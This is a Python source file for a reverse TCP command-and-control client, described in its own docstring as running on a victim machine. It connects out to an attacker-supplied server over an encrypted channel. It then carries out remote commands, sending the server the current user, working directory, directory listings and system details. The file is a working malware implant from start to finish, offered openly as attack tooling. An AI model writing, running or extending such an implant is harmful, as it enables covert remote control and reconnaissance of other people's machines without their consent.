#!/usr/bin/env python3
"""
Reverse TCP C2 Client - Runs on Victim machine.
Connects to attacker server and executes commands.
"""

import argparse
import socket
import sys
import subprocess
import platform
import json
import os
import getpass
from pathlib import Path

# Add parent directory to path for protocol import
sys.path.insert(0, str(Path(__file__).parent.parent))
from protocol import SecureChannel, ProtocolError


class ReverseC2Client:
    def __init__(self, host: str, port: int, key: bytes):
        self.host = host
        self.port = port
        self.channel = SecureChannel(key)
        self.sock = None
        self.running = False
    
    def connect(self):
        """Connect to the C2 server."""
        self.sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        try:
            self.sock.connect((self.host, self.port))
            print(f"[+] Connected to C2 server at {self.host}:{self.port}")
            self.running = True
            self._command_loop()
        except ConnectionRefusedError:
            print(f"[!] Connection refused - is server running on {self.host}:{self.port}?")
        except Exception as e:
            print(f"[!] Connection failed: {e}")
        finally:
            self._cleanup()
    
    def _command_loop(self):
        """Receive and execute commands from server."""
        while self.running:
            try:
                # Receive command
                data = self.channel.recv(self.sock)
                if data is None:
                    print("[!] Server disconnected")
                    break
                
                cmd = data.decode(errors='replace').strip()
                if not cmd:
                    continue
                
                if cmd == "exit":
                    print("[+] Received exit command")
                    break
                
                # Execute command and send response
                response = self._execute_command(cmd)
                self.channel.send(self.sock, response.encode())
                
            except ProtocolError as e:
                print(f"[!] Protocol error: {e}")
                break
            except Exception as e:
                error_msg = f"[!] Client error: {e}"
                print(error_msg)
                try:
                    self.channel.send(self.sock, error_msg.encode())
                except:
                    break
    
    def _execute_command(self, cmd: str) -> str:
        """Execute a command and return output."""
        parts = cmd.split()
        if not parts:
            return "[!] Empty command"
        
        command = parts[0].lower()
        args = parts[1:] if len(parts) > 1 else []
        
        try:
            if command == "whoami":
                return getpass.getuser()
            
            elif command == "pwd":
                return os.getcwd()
            
            elif command == "ls":
                path = args[0] if args else "."
                try:
                    entries = os.listdir(path)
                    if not entries:
                        return f"[+] {path} is empty"
                    return "\n".join(sorted(entries))
                except FileNotFoundError:
                    return f"[!] Path not found: {path}"
                except PermissionError:
                    return f"[!] Permission denied: {path}"
                except NotADirectoryError:
                    return f"[!] Not a directory: {path}"
            
            elif command == "sysinfo":
                info = {
                    "hostname": platform.node(),
                    "system": platform.system(),
                    "release": platform.release(),
                    "version": platform.version(),
                    "machine": platform.machine(),
                    "processor": platform.processor(),
                    "python_version": platform.python_version(),
                    "user": getpass.getuser(),
                    "cwd": os.getcwd(),
                }
                return json.dumps(info, indent=2)
            
            else:
                return f"[!] Unknown command: {command}. Available: whoami, pwd, ls, sysinfo, exit"
                
        except Exception as e:
            return f"[!] Command execution error: {e}"
    
    def _cleanup(self):
        """Clean up connection."""
        self.running = False
        if self.sock:
            try:
                self.sock.close()
            except:
                pass
        print("[+] Client disconnected")


def main():
    parser = argparse.ArgumentParser(description="Reverse TCP C2 Client")
    parser.add_argument("--host", required=True, help="C2 server IP address")
    parser.add_argument("--port", type=int, default=4444, help="C2 server port (default: 4444)")
    parser.add_argument("--key", required=True, help="Fernet encryption key (base64)")
    args = parser.parse_args()
    
    # Validate key
    try:
        key = args.key.encode() if isinstance(args.key, str) else args.key
        from cryptography.fernet import Fernet
        Fernet(key)
    except Exception as e:
        print(f"[!] Invalid key: {e}")
        sys.exit(1)
    
    client = ReverseC2Client(args.host, args.port, key)
    client.connect()


if __name__ == "__main__":
    main()